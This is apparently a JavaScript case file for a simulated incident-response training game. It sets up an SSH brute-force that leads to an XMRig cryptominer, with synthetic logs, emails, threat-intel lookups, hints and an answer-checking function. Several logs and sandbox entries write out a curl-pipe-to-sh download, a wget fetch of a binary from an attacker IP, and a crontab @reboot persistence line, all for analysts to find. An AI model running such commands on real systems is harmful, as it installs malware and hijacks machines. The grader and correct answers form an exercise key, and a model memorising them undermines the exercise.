/* ==========================================================================
   SENTINEL OS // Case 08 Dataset (INC-2026-08)
   "Exposed SSH Brute-Force & Cryptominer Deployment" (Medium)
   48 Logs across 2 Hosts (DMZ-WEB-03, FW-EDGE-01), 1 Verifiable Red Herring
   (Authorized Nessus Scanner 10.42.10.50), Heavy SSH Failed Password Noise,
   Regex/grep Isolation of Accepted Password -> /tmp/.kworker_upd + Crontab
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS || typeof CTIOS.registerCase !== 'function') return;

  const MINER_SHA256 =
    'e29a7c41b8d503f6c1a2e4b9d7f0518c3a6e4b2d9f810c7e5a3b4d2f6e8c9a12';

  function buildCase08Logs() {
    const failedUsers = ['root', 'admin', 'ubuntu', 'oracle', 'postgres', 'test', 'www-data', 'deploy'];
    const bruteIps = ['45.148.10.174', '185.220.100.241', '94.102.61.44', '45.148.10.174'];

    const pinned = {
      4: {
        timestamp: '2026-11-30 03:04:12.110',
        host: 'DMZ-WEB-03',
        eventType: 'Auth',
        source: 'sshd',
        details: 'Connection closed by authenticating user nessus-audit 10.42.10.50 port 54120 [preauth] (authorized Nessus vulnerability scan)',
        payload: { src_ip: '10.42.10.50', user: 'nessus-audit', service: 'sshd', note: 'Authorized IT Ops vulnerability scan' }
      },
      14: {
        timestamp: '2026-11-30 03:11:04.881',
        host: 'FW-EDGE-01',
        eventType: 'Network',
        source: 'iptables-dmz',
        details: 'ALLOW TCP 10.42.10.50:54902 -> 10.42.50.3:22 (internal Nessus-Scanner-01 scheduled SSH compliance check)',
        payload: { src_ip: '10.42.10.50', dest_ip: '10.42.50.3', dest_port: 22, action: 'ALLOW' }
      },
      28: {
        timestamp: '2026-11-30 03:18:42.509',
        host: 'DMZ-WEB-03',
        eventType: 'Auth',
        source: 'sshd',
        details: 'ALERT Accepted password for deploy from 45.148.10.174 port 48912 ssh2 (following 184 failed attempts)',
        payload: { user: 'deploy', src_ip: '45.148.10.174', port: 48912, result: 'ACCEPTED', service: 'sshd' }
      },
      30: {
        timestamp: '2026-11-30 03:18:55.118',
        host: 'DMZ-WEB-03',
        eventType: 'Process',
        source: 'bash',
        details: 'User deploy executed: curl -fsSL http://45.148.10.174/init.sh | sh',
        payload: { user: 'deploy', process_name: 'bash', command_line: 'curl -fsSL http://45.148.10.174/init.sh | sh', dest_ip: '45.148.10.174' }
      },
      32: {
        timestamp: '2026-11-30 03:18:57.904',
        host: 'DMZ-WEB-03',
        eventType: 'Process',
        source: 'wget',
        details: 'User deploy downloaded ELF binary: wget -qO /tmp/.kworker_upd http://45.148.10.174/bin/kworker_x64 && chmod +x /tmp/.kworker_upd (SHA-256: ' + MINER_SHA256 + ')',
        payload: { user: 'deploy', process_name: 'wget', command_line: 'wget -qO /tmp/.kworker_upd http://45.148.10.174/bin/kworker_x64', dest_ip: '45.148.10.174', sha256: MINER_SHA256 }
      },
      35: {
        timestamp: '2026-11-30 03:19:03.440',
        host: 'DMZ-WEB-03',
        eventType: 'Process',
        source: 'crontab',
        details: 'ALERT Persistence Installed: crontab entry added for user deploy -> "@reboot /tmp/.kworker_upd --donate-level=0 -o stratum+tcp://xmr-eu-pool.top:3333"',
        payload: { user: 'deploy', process_name: 'crontab', command_line: '@reboot /tmp/.kworker_upd --donate-level=0 -o stratum+tcp://xmr-eu-pool.top:3333', persistence: 'crontab' }
      },
      37: {
        timestamp: '2026-11-30 03:19:05.812',
        host: 'DMZ-WEB-03',
        eventType: 'DNS',
        source: '.kworker_upd',
        details: 'Query A xmr-eu-pool.top -> 193.142.146.88',
        payload: { src_ip: '10.42.50.3', process_name: '.kworker_upd', query: 'xmr-eu-pool.top', answer: '193.142.146.88' }
      },
      39: {
        timestamp: '2026-11-30 03:19:06.995',
        host: 'FW-EDGE-01',
        eventType: 'Network',
        source: 'iptables-dmz',
        details: 'ALERT Outbound Stratum Mining Traffic: TCP 10.42.50.3:41288 -> 193.142.146.88:3333 (xmr-eu-pool.top, XMRig Stratum JSON-RPC login)',
        payload: { src_ip: '10.42.50.3', dest_ip: '193.142.146.88', dest_domain: 'xmr-eu-pool.top', dest_port: 3333, protocol: 'stratum+tcp' }
      },
      42: {
        timestamp: '2026-11-30 03:21:30.204',
        host: 'DMZ-WEB-03',
        eventType: 'Process',
        source: 'systemd-monitor',
        details: 'CPU Utilization Spike Alert: process /tmp/.kworker_upd (PID 9418, user deploy) consuming 392% CPU (4 cores pinned)',
        payload: { user: 'deploy', process_name: '.kworker_upd', pid: 9418, cpu_pct: 392, sha256: MINER_SHA256 }
      },
      46: {
        timestamp: '2026-11-30 03:24:01.005',
        host: 'FW-EDGE-01',
        eventType: 'Network',
        source: 'iptables-dmz',
        details: 'Ongoing Stratum Share Submit: TCP 10.42.50.3:41288 -> 193.142.146.88:3333 (xmr-eu-pool.top, 42 shares submitted)',
        payload: { src_ip: '10.42.50.3', dest_ip: '193.142.146.88', dest_domain: 'xmr-eu-pool.top', dest_port: 3333 }
      }
    };

    const out = [];
    for (let i = 0; i < 48; i += 1) {
      const id = 'EVT-' + (8001 + i);
      if (pinned[i]) {
        out.push(Object.assign({ id: id }, pinned[i]));
        continue;
      }
      const totalSec = i * 32 + 4;
      const mins = Math.floor(totalSec / 60);
      const secs = totalSec % 60;
      const ts = '2026-11-30 03:' + String(mins).padStart(2, '0') + ':' + String(secs).padStart(2, '0') + '.' + String((i * 191) % 997).padStart(3, '0');

      if (i % 6 === 5) {
        out.push({
          id: id,
          timestamp: ts,
          host: 'FW-EDGE-01',
          eventType: 'Network',
          source: 'nginx-dmz',
          details: 'HTTP 200 GET /healthz from 10.42.10.22 (internal load balancer probe)',
          payload: { event_id: id, src_ip: '10.42.10.22', http_status: 200 }
        });
      } else {
        const u = failedUsers[i % failedUsers.length];
        const ip = bruteIps[i % bruteIps.length];
        const port = 42000 + i * 137;
        out.push({
          id: id,
          timestamp: ts,
          host: 'DMZ-WEB-03',
          eventType: 'Auth',
          source: 'sshd',
          details: 'Failed password for ' + u + ' from ' + ip + ' port ' + port + ' ssh2',
          payload: { event_id: id, user: u, src_ip: ip, port: port, result: 'FAILED', service: 'sshd' }
        });
      }
    }
    return out;
  }

  const case08 = {
    caseId: 'INC-2026-08',
    title: 'Exposed SSH Brute-Force & Cryptominer Deployment',
    shortLabel: 'INC-2026-08 — SSH Brute-Force & Cryptominer (Medium)',
    difficulty: 'Medium',
    affectedAsset: 'DMZ-WEB-03 / FW-EDGE-01',

    emails: [
      {
        id: 'c8-mail-001',
        fromName: 'Infrastructure Monitoring',
        fromEmail: 'noc-alerts@meridian-logistics.eu',
        to: 'cti-desk@meridian-logistics.eu',
        date: '2026-11-30 03:25',
        dateHeader: 'Mon, 30 Nov 2026 03:25:00 +0000',
        subject: '[ALERT] 100% CPU Spike & Anomalous Port 3333 Egress on DMZ-WEB-03',
        snippet: 'Linux DMZ web node DMZ-WEB-03 spiked to 392% CPU after a wave of SSH brute-force attempts on port 22...',
        escalated: true,
        attachments: [],
        body:
          'CTI Desk,\n\n' +
          'DMZ-WEB-03 (10.42.50.3, Ubuntu 22.04) suddenly hit 392% CPU across all 4 cores while FW-EDGE-01 detected persistent outbound TCP/3333 traffic.\n\n' +
          'Auth logs on DMZ-WEB-03 are flooded with SSH `Failed password` noise. Please:\n' +
          '  1. Use LogViewer Regex or Terminal `grep -E` to find the single successful SSH login (`Accepted password`) and attacker IP (ignore our internal Nessus scanner).\n' +
          '  2. Inspect the dropped binary in `/tmp/` (verify SHA-256 via VirusTotal, Malware Sandbox, and Terminal `strings`).\n' +
          '  3. Identify the persistence mechanism and Stratum mining pool domain.\n\n' +
          '— Infrastructure Monitoring',
        rawSource:
          'From: Infrastructure Monitoring <noc-alerts@meridian-logistics.eu>\n' +
          'To: cti-desk@meridian-logistics.eu\n' +
          'Date: Mon, 30 Nov 2026 03:25:00 +0000\n' +
          'Subject: [ALERT] 100% CPU Spike & Anomalous Port 3333 Egress on DMZ-WEB-03\n' +
          'X-Meridian-Ticket: INC-2026-08'
      },
      {
        id: 'c8-mail-002',
        fromName: 'Vulnerability Management',
        fromEmail: 'vuln-ops@meridian-logistics.eu',
        to: 'soc-team@meridian-logistics.eu',
        date: '2026-11-29 22:15',
        dateHeader: 'Sun, 29 Nov 2026 22:15:00 +0000',
        subject: 'Scheduled DMZ Nessus Vulnerability Scan (Nov 30 03:00 UTC)',
        snippet: 'Authorized Nessus-Scanner-01 (10.42.10.50) will perform SSH banner/auth checks against DMZ-WEB-03...',
        escalated: false,
        attachments: [],
        body:
          'Team,\n\n' +
          'Reminder: Our authorized vulnerability scanner **Nessus-Scanner-01** (`10.42.10.50`) is running scheduled SSH/TLS compliance checks against `DMZ-WEB-03` (`10.42.50.3`) between 03:00 and 03:30 UTC using probe account `nessus-audit`.\n\n' +
          '— Vulnerability Management',
        rawSource:
          'From: Vulnerability Management <vuln-ops@meridian-logistics.eu>\n' +
          'To: soc-team@meridian-logistics.eu\n' +
          'Date: Sun, 29 Nov 2026 22:15:00 +0000\n' +
          'Subject: Scheduled DMZ Nessus Vulnerability Scan (Nov 30 03:00 UTC)'
      }
    ],

    logs: buildCase08Logs(),

    osint: {
      hq: { label: 'Meridian HQ (Frankfurt, DE)', lat: 50.1109, lon: 8.6821 },

      virustotal: {
        [MINER_SHA256]: {
          indicator: MINER_SHA256,
          type: 'File (ELF 64-bit Linux Executable)',
          label: 'CoinMiner.Linux.XMRig.Kworker',
          verdict: 'malicious',
          detections: 54,
          totalEngines: 72,
          tags: ['elf-64', 'xmrig', 'cryptominer', 'stratum'],
          metadata: {
            'File Name': '.kworker_upd',
            'Dropped Path': '/tmp/.kworker_upd',
            'Mining Pool': 'stratum+tcp://xmr-eu-pool.top:3333',
            'Masquerading': 'Named .kworker_upd to mimic Linux kernel worker thread'
          },
          vendors: [
            { engine: 'ESET-NOD32', result: 'Linux/CoinMiner.XMRig.Gen' },
            { engine: 'CrowdStrike Falcon', result: 'PUP.Linux.XMRig.Miner' },
            { engine: 'ClamAV', result: 'Unix.Coinminer.XMRig-9942102' }
          ]
        },
        '45.148.10.174': {
          indicator: '45.148.10.174',
          type: 'IPv4 Address',
          label: 'SSH Brute-Force Bot & ELF Dropper Host',
          verdict: 'malicious',
          detections: 33,
          totalEngines: 92,
          tags: ['ssh-bruteforce', 'miner-staging', 'botnet'],
          metadata: {
            'ASN / Org': 'AS212238 Datacamp Limited (Warsaw, PL)',
            'Activity': 'Automated SSH credential stuffing & HTTP staging of /init.sh + /bin/kworker_x64'
          },
          vendors: [
            { engine: 'AbuseIPDB', result: '100% Confidence — SSH Brute Force' },
            { engine: 'URLhaus', result: 'Linux XMRig Dropper Server' }
          ]
        },
        'xmr-eu-pool.top': {
          indicator: 'xmr-eu-pool.top',
          type: 'Domain',
          label: 'Monero (XMR) Stratum Mining Pool Proxy',
          verdict: 'malicious',
          detections: 29,
          totalEngines: 92,
          tags: ['cryptojacking', 'stratum-pool', 'monero'],
          metadata: {
            'Resolved IP': '193.142.146.88',
            'Port': '3333/tcp (Stratum JSON-RPC)'
          },
          vendors: [
            { engine: 'Proofpoint ET', result: 'ET POLICY Cryptocurrency Miner Stratum Pool' },
            { engine: 'Cisco Umbrella', result: 'Cryptomining Infrastructure' }
          ]
        },
        '193.142.146.88': {
          indicator: '193.142.146.88',
          type: 'IPv4 Address',
          label: 'Stratum Mining Pool Endpoint (xmr-eu-pool.top)',
          verdict: 'malicious',
          detections: 27,
          totalEngines: 92,
          tags: ['cryptomining', 'port-3333'],
          metadata: { 'ASN / Org': 'AS49870 Alsycon B.V. (Netherlands)' },
          vendors: [{ engine: 'ThreatFox', result: 'XMRig Stratum Proxy' }]
        }
      },

      whois: {
        '45.148.10.174': {
          query: '45.148.10.174',
          objectType: 'IPv4 Netblock',
          registrar: 'RIPE NCC',
          created: '2022-01-15 UTC',
          updated: '2026-11-28 UTC',
          expires: 'N/A (Allocated Netblock)',
          registrantOrg: 'Datacamp Limited — Warsaw VPS',
          registrantCountry: 'PL',
          asn: 'AS212238',
          cidr: '45.148.10.0/24',
          status: ['ASSIGNED PA'],
          nameServers: ['ns1.datacamp.co.uk'],
          abuseEmail: 'abuse@datacamp.co.uk'
        },
        'xmr-eu-pool.top': {
          query: 'xmr-eu-pool.top',
          objectType: 'Domain',
          registrar: 'Gname.com Pte. Ltd.',
          created: '2026-11-12 04:19:00 UTC',
          updated: '2026-11-12 04:22:00 UTC',
          expires: '2027-11-12 04:19:00 UTC',
          registrantOrg: 'REDACTED FOR PRIVACY',
          registrantCountry: 'SG',
          status: ['clientTransferProhibited'],
          nameServers: ['ns1.gname-dns.com', 'ns2.gname-dns.com'],
          abuseEmail: 'abuse@gname.com'
        }
      },

      shodanAliases: {
        'xmr-eu-pool.top': '193.142.146.88'
      },

      shodan: {
        '45.148.10.174': {
          ip: '45.148.10.174',
          hostnames: [],
          org: 'Datacamp Limited',
          isp: 'Datacamp VPS Hosting',
          asn: 'AS212238',
          country: 'Poland (Warsaw)',
          lastSeen: '2026-11-30 03:10 UTC',
          services: [
            {
              port: 80,
              proto: 'TCP/HTTP',
              product: 'Python SimpleHTTP / nginx',
              banner: 'HTTP/1.1 200 OK\nServer: nginx/1.22.1\nContent-Type: application/octet-stream\n# Serves /init.sh and /bin/kworker_x64'
            }
          ]
        },
        '193.142.146.88': {
          ip: '193.142.146.88',
          hostnames: ['xmr-eu-pool.top'],
          org: 'Alsycon B.V.',
          isp: 'Alsycon Hosting NL',
          asn: 'AS49870',
          country: 'Netherlands (Amsterdam)',
          lastSeen: '2026-11-30 03:12 UTC',
          services: [
            {
              port: 3333,
              proto: 'TCP/Stratum',
              product: 'XMRig-Proxy 6.21',
              banner: '{"id":1,"jsonrpc":"2.0","method":"login","params":{"agent":"XMRig/6.21.1"}}'
            }
          ]
        }
      },

      geoip: {
        '45.148.10.174': {
          ip: '45.148.10.174',
          city: 'Warsaw',
          country: 'Poland',
          lat: 52.2297,
          lon: 21.0122,
          asn: 'AS212238',
          org: 'Datacamp Limited',
          verdict: 'malicious',
          context: 'SSH brute-force source that compromised account "deploy" on DMZ-WEB-03 and staged /tmp/.kworker_upd.'
        },
        '193.142.146.88': {
          ip: '193.142.146.88',
          city: 'Amsterdam',
          country: 'Netherlands',
          lat: 52.3676,
          lon: 4.9041,
          asn: 'AS49870',
          org: 'Alsycon B.V.',
          verdict: 'malicious',
          context: 'Monero Stratum mining pool proxy (xmr-eu-pool.top:3333).'
        },
        '185.220.100.241': {
          ip: '185.220.100.241',
          city: 'Nuremberg',
          country: 'Germany',
          lat: 49.4521,
          lon: 11.0767,
          asn: 'AS205100',
          org: 'F3 Netze Tor Exit',
          verdict: 'malicious',
          context: 'Background SSH scanner (all attempts failed).'
        }
      },

      codePaste: [],
      threatForum: [],

      sandbox: {
        [MINER_SHA256]: {
          filename: '.kworker_upd',
          sha256: MINER_SHA256,
          fileType: 'ELF 64-bit LSB Executable (Linux x86_64, UPX-packed XMRig)',
          size: '2.1 MB',
          verdict: 'malicious',
          score: 96,
          threatLabel: 'Linux.CoinMiner.XMRig (Cryptojacking)',
          environment: 'Ubuntu 22.04 x64 Sandbox (Detonated 120s)',
          processTree: [
            { depth: 0, name: 'sh (init.sh)', pid: '9384', cmdline: 'curl -fsSL http://45.148.10.174/init.sh | sh' },
            { depth: 1, name: 'wget', pid: '9391', cmdline: 'wget -qO /tmp/.kworker_upd http://45.148.10.174/bin/kworker_x64' },
            { depth: 1, name: 'crontab', pid: '9402', cmdline: 'crontab - (@reboot /tmp/.kworker_upd --donate-level=0 -o stratum+tcp://xmr-eu-pool.top:3333)' },
            { depth: 1, name: '.kworker_upd', pid: '9418', cmdline: '/tmp/.kworker_upd --donate-level=0 -o stratum+tcp://xmr-eu-pool.top:3333' }
          ],
          networkActivity: [
            { type: 'HTTP Stage', dest: 'http://45.148.10.174/bin/kworker_x64', details: 'Downloads 2.1 MB packed XMRig ELF binary' },
            { type: 'Stratum Pool', dest: 'xmr-eu-pool.top:3333 (193.142.146.88)', details: 'Monero RandomX mining pool connection' }
          ],
          persistence: [
            { kind: 'Linux Crontab', path: '/var/spool/cron/crontabs/deploy', value: '@reboot /tmp/.kworker_upd --donate-level=0 -o stratum+tcp://xmr-eu-pool.top:3333' }
          ],
          strings: [
            'XMRig/6.21.1 (Linux x86_64)',
            'stratum+tcp://xmr-eu-pool.top:3333',
            '48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD',
            '@reboot /tmp/.kworker_upd'
          ]
        }
      },

      strings: {
        '.kworker_upd': {
          name: '.kworker_upd (/tmp/.kworker_upd)',
          lines: [
            'XMRig/6.21.1 (Linux x86_64)',
            'stratum+tcp://xmr-eu-pool.top:3333',
            '193.142.146.88:3333',
            '--donate-level=0',
            'RandomX CPU Mining Engine'
          ]
        },
        'kworker_upd': {
          name: '.kworker_upd (/tmp/.kworker_upd)',
          lines: [
            'XMRig/6.21.1 (Linux x86_64)',
            'stratum+tcp://xmr-eu-pool.top:3333',
            '193.142.146.88:3333',
            '--donate-level=0'
          ]
        }
      },

      httpHeaders: {
        'http://45.148.10.174/init.sh': [
          'HTTP/1.1 200 OK',
          'Server: nginx/1.22.1',
          'Content-Type: text/x-shellscript',
          'Content-Length: 412'
        ],
        '45.148.10.174': [
          'HTTP/1.1 200 OK',
          'Server: nginx/1.22.1'
        ]
      },

      dns: {
        'xmr-eu-pool.top': {
          A: ['xmr-eu-pool.top. 300 IN A 193.142.146.88']
        }
      }
    },

    teamchat: {
      triageChannelName: 'inc-2026-08-triage',
      triageTopic: 'SSH Brute-Force & Linux Cryptominer · DMZ-WEB-03 & FW-EDGE-01',
      triageMessages: [
        {
          author: 'Infrastructure Monitoring',
          initials: 'IM',
          role: 'NOC Alert',
          kind: 'bot',
          time: '03:25',
          body:
            'Medium Incident Opened (INC-2026-08): DMZ-WEB-03 spiked to 392% CPU after heavy SSH brute-force activity. Cut through the failed-login noise to find the successful compromise, dropped miner binary, persistence, and pool domain.'
        }
      ],
      dmMessages: [
        {
          author: 'Marek Novák',
          initials: 'MN',
          role: 'Lead CTI Analyst',
          kind: 'mentor',
          time: '03:26',
          body:
            'Classic Linux DMZ cryptojacking case — great practice for Regex & CLI hunting. Use LogViewer `.*` Regex or Terminal `grep -E "Accepted|wget|crontab"` to jump straight past the `Failed password` flood, and remember to exclude the authorized Nessus scanner from Mail Client.'
        }
      ],
      hints: [
        {
          id: 'h8-1',
          question: 'How do I quickly cut through the SSH Failed password noise?',
          reply:
            'In LogViewer, filter for `Accepted password` (or run `grep -E "Accepted|curl|crontab" logs` in Terminal). Ignore `10.42.10.50` — that is our authorized Nessus scanner.'
        },
        {
          id: 'h8-2',
          question: 'Where do I inspect the dropped cryptominer binary?',
          reply:
            'Check EVT-8033 for the SHA-256 of `/tmp/.kworker_upd`, then inspect it in **VirusTotal**, **Malware Sandbox**, or run `strings .kworker_upd` in **Terminal**.'
        },
        {
          id: 'h8-3',
          question: 'How did the miner persist across reboots and where does it connect?',
          reply:
            'Check EVT-8036 (`crontab`) for the `@reboot` persistence entry and EVT-8038..8040 for the Stratum mining pool domain (`xmr-eu-pool.top`) on port `3333`.'
        }
      ]
    },

    evaluation: {
      recommendedTlp: 'TLP:AMBER',
      tlpOptions: [
        { value: 'TLP:CLEAR', label: 'TLP:CLEAR — Unlimited disclosure' },
        { value: 'TLP:GREEN', label: 'TLP:GREEN — Community-wide sharing' },
        { value: 'TLP:AMBER', label: 'TLP:AMBER — Limited organizational need-to-know' },
        { value: 'TLP:RED', label: 'TLP:RED — Named recipients only' }
      ],
      fields: [
        {
          key: 'attackerIp',
          label: 'Attacker Source IP',
          hint: 'IP that achieved Accepted password via SSH brute-force',
          placeholder: 'e.g. 45.148.x.x',
          stixType: 'ipv4'
        },
        {
          key: 'compromisedAccount',
          label: 'Compromised Linux Account',
          hint: 'Username accepted by sshd on DMZ-WEB-03',
          placeholder: 'e.g. username',
          stixType: 'artifact'
        },
        {
          key: 'minerHash',
          label: 'Dropped Miner Binary SHA-256',
          hint: 'Hash of /tmp/.kworker_upd',
          placeholder: '64-character hex SHA-256 hash',
          stixType: 'sha256'
        },
        {
          key: 'persistenceOrPool',
          label: 'Persistence Mechanism or Mining Pool Domain',
          hint: 'Linux persistence entry (crontab) or Stratum pool domain',
          placeholder: 'e.g. crontab or xmr-....top',
          stixType: 'persistence'
        }
      ],
      mitreOptions: [
        { id: 'T1110', name: 'Brute Force', tactic: 'Credential Access', correct: true, reason: '184+ SSH password brute-force attempts against DMZ-WEB-03 culminating in Accepted password for deploy.' },
        { id: 'T1053.003', name: 'Scheduled Task/Job: Cron', tactic: 'Persistence', correct: true, reason: 'Attacker installed @reboot /tmp/.kworker_upd persistence via crontab.' },
        { id: 'T1496', name: 'Resource Hijacking', tactic: 'Impact', correct: true, reason: 'XMRig miner (/tmp/.kworker_upd) pinned CPU to 392% mining Monero via xmr-eu-pool.top:3333.' },
        { id: 'T1176', name: 'Browser Extensions', tactic: 'Persistence', correct: false, reason: 'Distractor: DMZ-WEB-03 is a headless Linux web server with no browser extensions.' },
        { id: 'T1566.001', name: 'Spearphishing Attachment', tactic: 'Initial Access', correct: false, reason: 'Distractor: Initial access was SSH brute-force, not phishing.' }
      ],
      evaluate: function (draft, normalize, normalizePayload) {
        const items = [];

        const ipVal = normalize(draft.attackerIp || '');
        if (ipVal === '45.148.10.174') {
          items.push({ label: 'Attacker Source IP', status: 'pass', detail: 'Accurate. 45.148.10.174 (Warsaw, PL) compromised the deploy account and staged the ELF miner.' });
        } else if (ipVal === '10.42.10.50') {
          items.push({ label: 'Attacker Source IP', status: 'miss', detail: 'Red Herring: 10.42.10.50 is the authorized internal Nessus vulnerability scanner.' });
        } else {
          items.push({ label: 'Attacker Source IP', status: 'miss', detail: 'Filter DMZ-WEB-03 Auth logs for "Accepted password" to isolate the attacker IPv4.' });
        }

        const acct = String(draft.compromisedAccount || '').trim().toLowerCase();
        if (acct === 'deploy') {
          items.push({ label: 'Compromised Linux Account', status: 'pass', detail: 'Accurate. The Linux user account "deploy" was compromised via SSH brute-force.' });
        } else {
          items.push({ label: 'Compromised Linux Account', status: 'miss', detail: 'Check the "Accepted password" sshd event (EVT-8029) for the compromised username.' });
        }

        const hashVal = String(draft.minerHash || '').trim().toLowerCase().replace(/^sha-?256:\s*/i, '');
        if (hashVal === MINER_SHA256) {
          items.push({ label: 'Dropped Miner Binary SHA-256', status: 'pass', detail: 'Accurate. Matches /tmp/.kworker_upd (XMRig Linux ELF cryptominer).' });
        } else {
          items.push({ label: 'Dropped Miner Binary SHA-256', status: 'miss', detail: 'Locate the 64-character SHA-256 hash of /tmp/.kworker_upd in EVT-8033 or Malware Sandbox.' });
        }

        const pp = normalizePayload(draft.persistenceOrPool || '');
        if (pp.indexOf('cron') !== -1 || pp.indexOf('@reboot') !== -1 || pp.indexOf('xmr-eu-pool.top') !== -1 || pp.indexOf('193.142.146.88') !== -1) {
          items.push({ label: 'Persistence / Mining Pool', status: 'pass', detail: 'Accurate. Crontab @reboot persistence and Stratum mining pool xmr-eu-pool.top:3333 confirmed.' });
        } else {
          items.push({ label: 'Persistence / Mining Pool', status: 'miss', detail: 'Specify the crontab persistence entry or the Stratum mining pool domain (xmr-eu-pool.top).' });
        }

        return items;
      }
    }
  };

  CTIOS.registerCase(case08);
})(window);
